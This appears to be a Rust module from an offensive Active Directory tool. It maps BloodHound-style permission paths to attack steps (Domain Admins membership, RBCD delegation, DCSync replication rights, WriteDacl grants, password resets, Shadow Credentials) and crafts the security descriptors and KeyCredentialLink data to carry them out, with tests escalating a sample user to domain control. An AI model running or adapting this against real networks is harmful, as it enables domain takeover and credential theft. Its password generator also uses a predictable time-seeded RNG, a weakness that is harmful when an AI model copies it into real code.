// steps.rs — turn an ACL path into actionable steps and craft the needed
// security descriptors (RBCD, DCSync, ACL grant).

use crate::bh::{Edge, Graph, Node};
use anyhow::{bail, Result};

#[derive(Debug, Clone, PartialEq)]
pub enum Action {
    AddMember,
    Rbcd,
    Dcsync,
    GrantAcl,
    ForceChangePassword,
    ShadowCredentials,
    Manual(String),
}

#[derive(Debug, Clone)]
pub struct Step {
    pub action: Action,
    pub right: String,
    pub from_sid: String,
    pub from_dn: String,
    pub to_sid: String,
    pub to_dn: String,
    pub to_type: String,
}

impl Step {
    pub fn describe(&self) -> String {
        match &self.action {
            Action::AddMember => format!("AddMember: {} -> {}", self.from_dn, self.to_dn),
            Action::Rbcd => format!("RBCD: {} can delegate to {}", self.from_dn, self.to_dn),
            Action::Dcsync => format!("DCSync: grant replication rights on {} to {}", self.to_dn, self.from_dn),
            Action::GrantAcl => format!("WriteDacl: grant full control on {} to {}", self.to_dn, self.from_dn),
            Action::ForceChangePassword => format!("ForceChangePassword: reset password of {}", self.to_dn),
            Action::ShadowCredentials => format!("ShadowCredentials: add key credential to {}", self.to_dn),
            Action::Manual(m) => format!("Manual ({}): {}", self.right, m),
        }
    }
}

fn node_or_empty(g: &Graph, sid: &str) -> Node {
    g.node(sid).cloned().unwrap_or_default()
}

pub fn plan(g: &Graph, path: &[Edge]) -> Vec<Step> {
    let mut steps = Vec::new();
    for e in path {
        let from = node_or_empty(g, &e.from);
        let to = node_or_empty(g, &e.to);
        let right = e.right.to_lowercase();
        let action = if right == "memberof" {
            Action::Manual("already a group member".to_string())
        } else if to.object_type.contains("group") {
            match right.as_str() {
                "genericall" | "genericwrite" | "addmember" | "owns" | "writeowner" | "allrights" => Action::AddMember,
                "writedacl" => Action::GrantAcl,
                other => Action::Manual(format!("{} on group", other)),
            }
        } else if to.object_type.contains("computer") {
            match right.as_str() {
                "genericall" | "genericwrite" | "owns" => Action::Rbcd,
                "writedacl" => Action::GrantAcl,
                "shadowcredentials" => Action::ShadowCredentials,
                "forcechangepassword" => Action::ForceChangePassword,
                other => Action::Manual(format!("{} on computer", other)),
            }
        } else if to.object_type.contains("user") {
            match right.as_str() {
                "forcechangepassword" => Action::ForceChangePassword,
                "shadowcredentials" | "genericall" | "genericwrite" | "owns" | "writeowner" | "allrights" => {
                    Action::ShadowCredentials
                }
                "writedacl" => Action::GrantAcl,
                other => Action::Manual(format!("{} on user", other)),
            }
        } else if to.object_type.contains("domain") {
            match right.as_str() {
                "writedacl" | "genericall" | "owns" => Action::Dcsync,
                other => Action::Manual(format!("{} on domain", other)),
            }
        } else if right == "forcechangepassword" {
            Action::ForceChangePassword
        } else if right == "shadowcredentials" {
            Action::ShadowCredentials
        } else {
            Action::Manual(format!("{} on {}", e.right, to.object_type))
        };
        steps.push(Step {
            action,
            right: e.right.clone(),
            from_sid: e.from.clone(),
            from_dn: from.dn,
            to_sid: e.to.clone(),
            to_dn: to.dn,
            to_type: to.object_type,
        });
    }
    steps
}

// ---------------------------------------------------------------------------
// Security descriptor helpers
// ---------------------------------------------------------------------------

/// Little-endian GUID encoding used inside object ACEs.
pub fn guid_bytes(s: &str) -> [u8; 16] {
    let mut out = [0u8; 16];
    let p: Vec<&str> = s.split('-').collect();
    if p.len() != 5 {
        return out;
    }
    let d1 = u32::from_str_radix(p[0], 16).unwrap_or(0);
    let d2 = u16::from_str_radix(p[1], 16).unwrap_or(0);
    let d3 = u16::from_str_radix(p[2], 16).unwrap_or(0);
    out[0..4].copy_from_slice(&d1.to_le_bytes());
    out[4..6].copy_from_slice(&d2.to_le_bytes());
    out[6..8].copy_from_slice(&d3.to_le_bytes());
    let tail = format!("{}{}", p[3], p[4]);
    for i in 0..8 {
        if let Some(h) = tail.get(i * 2..i * 2 + 2) {
            if let Ok(b) = u8::from_str_radix(h, 16) {
                out[8 + i] = b;
            }
        }
    }
    out
}

/// ACCESS_ALLOWED_OBJECT_ACE carrying a control-access right (extended right GUID).
pub fn object_ace(sid: &[u8], object_guid: &str) -> Vec<u8> {
    let guid = guid_bytes(object_guid);
    let size = 4 + 4 + 4 + 16 + sid.len();
    let mut ace = Vec::new();
    ace.push(0x05); // ACCESS_ALLOWED_OBJECT_ACE
    ace.push(0x00);
    ace.extend_from_slice(&(size as u16).to_le_bytes());
    ace.extend_from_slice(&0x0000_0100u32.to_le_bytes()); // control access
    ace.extend_from_slice(&0x0000_0001u32.to_le_bytes()); // ACE_OBJECT_TYPE_PRESENT
    ace.extend_from_slice(&guid);
    ace.extend_from_slice(sid);
    ace
}

/// Plain ACCESS_ALLOWED_ACE.
pub fn allow_ace(sid: &[u8], mask: u32) -> Vec<u8> {
    let size = 4 + 4 + sid.len();
    let mut ace = Vec::new();
    ace.push(0x00);
    ace.push(0x00);
    ace.extend_from_slice(&(size as u16).to_le_bytes());
    ace.extend_from_slice(&mask.to_le_bytes());
    ace.extend_from_slice(sid);
    ace
}

pub fn build_sd(owner: &[u8], group: &[u8], aces: &[Vec<u8>]) -> Vec<u8> {
    let mut aces_bytes = Vec::new();
    for a in aces {
        aces_bytes.extend_from_slice(a);
    }
    let mut out = vec![1u8, 0];
    out.extend_from_slice(&0x8004u16.to_le_bytes()); // self-relative | DACL present
    let o_off = 20u32;
    let g_off = o_off + owner.len() as u32;
    let d_off = g_off + group.len() as u32;
    out.extend_from_slice(&o_off.to_le_bytes());
    out.extend_from_slice(&g_off.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&d_off.to_le_bytes());
    out.extend_from_slice(owner);
    out.extend_from_slice(group);
    out.push(2);
    out.push(0);
    out.extend_from_slice(&((8 + aces_bytes.len()) as u16).to_le_bytes());
    out.extend_from_slice(&(aces.len() as u16).to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&aces_bytes);
    out
}

/// msDS-AllowedToActOnBehalfOfOtherIdentity: delegate gets full control.
pub fn rbcd_sd(delegate_sid: &[u8]) -> Vec<u8> {
    let admins = certi::sd::sid_from_string("S-1-5-32-544");
    build_sd(&admins, &admins, &[allow_ace(delegate_sid, 0x000F_01FF)])
}

pub const DCSYNC_GUIDS: &[&str] = &[
    "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2", // DS-Replication-Get-Changes
    "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2", // DS-Replication-Get-Changes-All
    "89e95b76-444d-4c62-991a-0facbeda640c", // DS-Replication-Get-Changes-In-Filtered-Set
];

pub fn dcsync_aces(grantee_sid: &[u8]) -> Vec<Vec<u8>> {
    DCSYNC_GUIDS.iter().map(|g| object_ace(grantee_sid, g)).collect()
}

/// Append ACEs to the DACL of a self-relative security descriptor.
pub fn add_aces(sd: &[u8], new_aces: &[Vec<u8>]) -> Result<Vec<u8>> {
    if sd.len() < 20 {
        bail!("security descriptor too short");
    }
    let control = u16::from_le_bytes([sd[2], sd[3]]);
    if control & 0x8000 == 0 {
        bail!("not a self-relative security descriptor");
    }
    let owner_off = u32::from_le_bytes([sd[4], sd[5], sd[6], sd[7]]) as usize;
    let group_off = u32::from_le_bytes([sd[8], sd[9], sd[10], sd[11]]) as usize;
    let dacl_off = u32::from_le_bytes([sd[16], sd[17], sd[18], sd[19]]) as usize;
    if owner_off == 0 || group_off <= owner_off || group_off > sd.len() {
        bail!("invalid owner/group offsets");
    }
    if dacl_off == 0 || dacl_off + 8 > sd.len() {
        bail!("no DACL to extend");
    }
    let owner = sd[owner_off..group_off].to_vec();
    let group = sd[group_off..dacl_off].to_vec();

    let dacl = &sd[dacl_off..];
    let dacl_rev = dacl[0];
    let dacl_size = u16::from_le_bytes([dacl[2], dacl[3]]) as usize;
    let ace_count = u16::from_le_bytes([dacl[4], dacl[5]]);
    if dacl_size > dacl.len() || dacl_size < 8 {
        bail!("truncated DACL");
    }
    let old_aces = &dacl[8..dacl_size];

    let mut aces = old_aces.to_vec();
    for a in new_aces {
        aces.extend_from_slice(a);
    }

    let mut out = Vec::new();
    out.push(1);
    out.push(0);
    out.extend_from_slice(&(control | 0x0004u16).to_le_bytes());
    let o_off = 20u32;
    let g_off = o_off + owner.len() as u32;
    let d_off = g_off + group.len() as u32;
    out.extend_from_slice(&o_off.to_le_bytes());
    out.extend_from_slice(&g_off.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&d_off.to_le_bytes());
    out.extend_from_slice(&owner);
    out.extend_from_slice(&group);
    out.push(dacl_rev);
    out.push(0);
    out.extend_from_slice(&((8 + aces.len()) as u16).to_le_bytes());
    out.extend_from_slice(&(ace_count + new_aces.len() as u16).to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&aces);
    Ok(out)
}

// ---------------------------------------------------------------------------
// ForceChangePassword (unicodePwd) and ShadowCredentials (KeyCredentialLink)
// ---------------------------------------------------------------------------

/// LDAP unicodePwd value: UTF-16LE of the quoted password.
pub fn unicode_pwd_value(password: &str) -> Vec<u8> {
    let quoted = format!("\"{}\"", password);
    quoted.encode_utf16().flat_map(|c| c.to_le_bytes()).collect()
}

fn der_len(out: &mut Vec<u8>, len: usize) {
    if len < 128 {
        out.push(len as u8);
    } else if len < 256 {
        out.push(0x81);
        out.push(len as u8);
    } else {
        out.push(0x82);
        out.push((len >> 8) as u8);
        out.push((len & 0xFF) as u8);
    }
}

fn der_tlv(tag: u8, content: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    der_len(&mut out, content.len());
    out.extend_from_slice(content);
    out
}

fn der_seq(parts: &[Vec<u8>]) -> Vec<u8> {
    let mut body = Vec::new();
    for p in parts {
        body.extend_from_slice(p);
    }
    der_tlv(0x30, &body)
}

fn der_int_be(mut content: Vec<u8>) -> Vec<u8> {
    if content.first().map(|b| b & 0x80 != 0).unwrap_or(false) {
        content.insert(0, 0);
    }
    der_tlv(0x02, &content)
}

/// SubjectPublicKeyInfo for an RSA key (n, e as big-endian magnitudes).
pub fn spki_rsa(n: &[u8], e: &[u8]) -> Vec<u8> {
    let alg = der_seq(&[
        der_tlv(0x06, &[0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x01, 0x01]),
        der_tlv(0x05, &[]),
    ]);
    let pubkey = der_seq(&[der_int_be(n.to_vec()), der_int_be(e.to_vec())]);
    let mut bitstr = vec![0x00u8];
    bitstr.extend_from_slice(&pubkey);
    der_seq(&[alg, der_tlv(0x03, &bitstr)])
}

/// KeyCredentialLink DER (MS-KILE 2.2.9):
/// SEQUENCE { [0] version=2, [1] deviceID GUID, [2] keyID GUID,
///            [3] keyMaterial OCTET (SPKI DER) }
pub fn key_credential_link(spki: &[u8], device_id: &[u8; 16], key_id: &[u8; 16]) -> Vec<u8> {
    der_seq(&[
        der_tlv(0xA0, &der_tlv(0x02, &[2])),
        der_tlv(0xA1, &der_tlv(0x04, device_id)),
        der_tlv(0xA2, &der_tlv(0x04, key_id)),
        der_tlv(0xA3, &der_tlv(0x04, spki)),
    ])
}

/// Small xorshift RNG seeded from time+pid for GUID/password generation
/// (identifiers are not secret; the RSA key itself comes from OS entropy
/// in the adpeas generator).
pub fn rand_bytes(n: usize) -> Vec<u8> {
    let mut seed = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0x9E37_79B9_7F4A_7C15)
        ^ ((std::process::id() as u64) << 32);
    let mut out = Vec::with_capacity(n);
    while out.len() < n {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        out.extend_from_slice(&seed.to_le_bytes());
    }
    out.truncate(n);
    out
}

pub fn random_guid() -> [u8; 16] {
    rand_bytes(16).try_into().unwrap()
}

pub fn generate_password() -> String {
    const CHARS: &[u8] = b"ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnpqrstuvwxyz23456789!@#$%&*";
    let bytes = rand_bytes(20);
    bytes
        .iter()
        .map(|b| CHARS[*b as usize % CHARS.len()] as char)
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::bh::Graph;

    fn graph() -> Graph {
        let json = r#"{"data":[
          {"ObjectIdentifier":"S-1-5-21-1-2-3-1105","Properties":{"name":"ALICE","distinguishedname":"CN=alice,CN=Users,DC=T,DC=L","objecttype":"User"},"Aces":[]},
          {"ObjectIdentifier":"S-1-5-21-1-2-3-512","Properties":{"name":"DA","distinguishedname":"CN=Domain Admins,CN=Users,DC=T,DC=L","objecttype":"Group"},"Aces":[{"PrincipalSID":"S-1-5-21-1-2-3-1105","RightName":"GenericAll"}]},
          {"ObjectIdentifier":"S-1-5-21-1-2-3-1001","Properties":{"name":"WS1","distinguishedname":"CN=WS1,CN=Computers,DC=T,DC=L","objecttype":"Computer"},"Aces":[{"PrincipalSID":"S-1-5-21-1-2-3-1105","RightName":"GenericWrite"}]},
          {"ObjectIdentifier":"S-1-5-21-1-2-3","Properties":{"name":"T.L","distinguishedname":"DC=T,DC=L","objecttype":"Domain"},"Aces":[{"PrincipalSID":"S-1-5-21-1-2-3-1105","RightName":"WriteDacl"}]}
        ]}"#;
        Graph::from_json(json).unwrap()
    }

    #[test]
    fn plan_maps_rights_to_actions() {
        let g = graph();
        let p = g.find_path("S-1-5-21-1-2-3-1105", "S-1-5-21-1-2-3-512").unwrap();
        let steps = plan(&g, &p);
        assert_eq!(steps.len(), 1);
        assert_eq!(steps[0].action, Action::AddMember);
        assert!(steps[0].to_dn.contains("Domain Admins"));

        let p = g.find_path("S-1-5-21-1-2-3-1105", "S-1-5-21-1-2-3-1001").unwrap();
        assert_eq!(plan(&g, &p)[0].action, Action::Rbcd);

        let p = g.find_path("S-1-5-21-1-2-3-1105", "S-1-5-21-1-2-3").unwrap();
        assert_eq!(plan(&g, &p)[0].action, Action::Dcsync);
    }

    #[test]
    fn guid_encoding() {
        let b = guid_bytes("1131f6aa-9c07-11d1-f79f-00c04fc2dcd2");
        assert_eq!(&b[0..4], &[0xaa, 0xf6, 0x31, 0x11]);
        assert_eq!(&b[4..6], &[0x07, 0x9c]);
        assert_eq!(&b[6..8], &[0xd1, 0x11]);
        assert_eq!(&b[8..16], &[0xf7, 0x9f, 0x00, 0xc0, 0x4f, 0xc2, 0xdc, 0xd2]);
    }

    #[test]
    fn rbcd_and_dcsync_aces_parse_back() {
        let delegate = certi::sd::sid_from_string("S-1-5-21-1-2-3-1105");
        let sd = rbcd_sd(&delegate);
        let aces = certi::sd::parse_aces(&sd);
        assert_eq!(aces.len(), 1);
        assert_eq!(aces[0].sid, "S-1-5-21-1-2-3-1105");
        assert_eq!(aces[0].mask, 0x000F01FF);

        let base = rbcd_sd(&delegate);
        let extended = add_aces(&base, &dcsync_aces(&delegate)).unwrap();
        let aces = certi::sd::parse_aces(&extended);
        assert_eq!(aces.len(), 4); // 1 base + 3 dcsync
        assert!(aces.iter().filter(|a| a.mask == 0x100).count() >= 3);
    }

    #[test]
    fn add_aces_rejects_garbage() {
        assert!(add_aces(b"short", &[vec![0u8; 4]]).is_err());
        assert!(add_aces(&[1, 0, 0, 0, 20, 0, 0, 0, 20, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0], &[]).is_err());
    }

    #[test]
    fn unicode_pwd_and_keycred_shapes() {
        // unicodePwd = UTF-16LE of "\"Passw0rd!\""
        let v = unicode_pwd_value("Passw0rd!");
        let expected: Vec<u8> = "\"Passw0rd!\"".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        assert_eq!(v, expected);

        // SPKI for a toy RSA key (n=0xC0FFEE01 has the high bit set -> padded)
        let spki = spki_rsa(&[0xC0, 0xFF, 0xEE, 0x01], &[0x01, 0x00, 0x01]);
        assert_eq!(spki[0], 0x30); // SEQUENCE
        assert!(spki.windows(7).any(|w| w == [0x02, 0x05, 0x00, 0xC0, 0xFF, 0xEE, 0x01]));
        assert!(spki.windows(11).any(|w| w == [0x06, 0x09, 0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x01, 0x01]));

        // KeyCredentialLink wraps the SPKI with version [0]=2 and GUID fields
        let link = key_credential_link(&spki, &[1u8; 16], &[2u8; 16]);
        assert_eq!(link[0], 0x30);
        assert!(link.windows(3).any(|w| w == [0xA0, 0x03, 0x02]));
        assert!(link.windows(18).any(|w| w == [0xA1u8, 0x12, 0x04, 0x10, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]));
        assert!(link.windows(spki.len()).any(|w| w == spki.as_slice()));
    }
}
